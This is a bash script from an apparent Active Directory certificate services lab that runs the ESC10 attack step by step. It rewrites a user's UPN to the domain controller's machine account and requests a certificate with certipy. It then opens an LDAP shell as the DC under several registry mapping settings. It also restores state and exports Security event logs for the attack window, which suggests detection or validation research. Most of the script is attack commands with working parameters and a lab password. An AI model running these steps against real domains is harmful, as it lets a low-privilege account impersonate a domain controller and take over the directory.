#!/usr/bin/env bash
# 4bc/27-esc10.sh - row 27. Part A: SCBE=1 and CMM 0x1F cells in the ESC10
# 2x2 (case 2, machine UPN, Schannel bind). Part B: re-export the DC01
# Security events over the original 01:39-01:50 attack window.
set -uo pipefail
cd "$(dirname "$0")"
source ./lib.sh
OUT="$EVID/27-esc10"; mkdir -p "$OUT"
guard_branch esc-full "$DC01_NAME"
push "$DC01_NAME" "$LAB/r3/ps/r3-21-dc-config.ps1"
push "$DC01_NAME" "$LAB/r3/ps/r3-22-dc-upn.ps1"
push "$DC01_NAME" "$LAB/4bc/ps/4bc-27-dc-window.ps1"

log "part B: DC01 Security window 02/12 01:39-01:52"
gc "$DC01_NAME" 300000 -Command "& 'C:\lab\4bc-27-dc-window.ps1'" | tail -4
pull "$DC01_NAME" 'C:\lab\export\4bc-sec-4bc27.txt' "$OUT/dc-window-counts.txt"
pull "$DC01_NAME" 'C:\lab\export\4bc-sec-4bc27.xml'  "$OUT/dc-window-events.xml"
grep -a "log_oldest\|log_newest\|id=" "$OUT/dc-window-counts.txt" 2>/dev/null

log "part A: case 2 certificate (alice UPN -> DC01\$)"
gc "$DC01_NAME" 120000 -Command "& 'C:\lab\r3-22-dc-upn.ps1' -Action set -User alice -Upn 'DC01\$@lab.local' -Tag 4bc27" | tail -3
pull "$DC01_NAME" 'C:\lab\export\r3-upn-4bc27.txt' "$OUT/state-upn-set.txt"
kali "cd /tmp/r3/4bc && rm -f c2*; timeout 120 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template User -out c2 > c2-req.txt 2>&1; echo RC=\$? >> c2-req.txt"
gc "$DC01_NAME" 120000 -Command "& 'C:\lab\r3-22-dc-upn.ps1' -Action restore -User alice -Tag 4bc27" | tail -3
pull "$DC01_NAME" 'C:\lab\export\r3-upn-4bc27.txt' "$OUT/state-upn-restore.txt"
pull_kali_dir /tmp/r3/4bc "$OUT/kali" >/dev/null 2>&1
grep -a "Got certificate\|SAN UPN\|object SID\|Request ID" "$OUT/kali/c2-req.txt" 2>/dev/null | head -5

log "part A: Schannel bind grid"
run_cell() { # run_cell <scbe> <cmm> <label>
  local scbe="$1" cmm="$2" lbl="$3"
  set_dc "$scbe" "$cmm" "27-$lbl" >/dev/null 2>&1
  kali "cd /tmp/r3/4bc && rm -f cell.ccache; printf 'whoami\n' | KRB5CCNAME=/tmp/r3/4bc/cell.ccache timeout 120 certipy auth -pfx c2.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > cell-$lbl.txt 2>&1; echo RC=\$? >> cell-$lbl.txt"
  pull_kali_dir /tmp/r3/4bc "$OUT/kali" >/dev/null 2>&1
  printf '%-16s %s\n' "$lbl" "$(grep -aE "Authenticated to|did not return an identity|error|Error|RC=" "$OUT/kali/cell-$lbl.txt" | tr '\n' ' ' | cut -c1-160)"
}
run_cell 2 0x18 scbe2-cmm18
run_cell 2 0x1F scbe2-cmm1f
run_cell 1 0x18 scbe1-cmm18
run_cell 1 0x4  scbe1-cmm4
run_cell 1 0x1F scbe1-cmm1f
run_cell 0 0x1F scbe0-cmm1f
run_cell absent 0x1F absent-cmm1f
run_cell absent 0x18 absent-cmm18

log "restore DC01 mapping state (SCBE=2, CMM=0x18 as found at esc-full)"
set_dc 2 0x18 "27-restore" >/dev/null 2>&1
grep -a "after_scbe\|after_cmm" "$OUT/state-dc-27-restore.txt" 2>/dev/null

log "cleanup: delete case 2 pfx artifacts (UPN already restored)"
tail -3 "$OUT/state-upn-restore.txt"
log "ROW27_DONE"
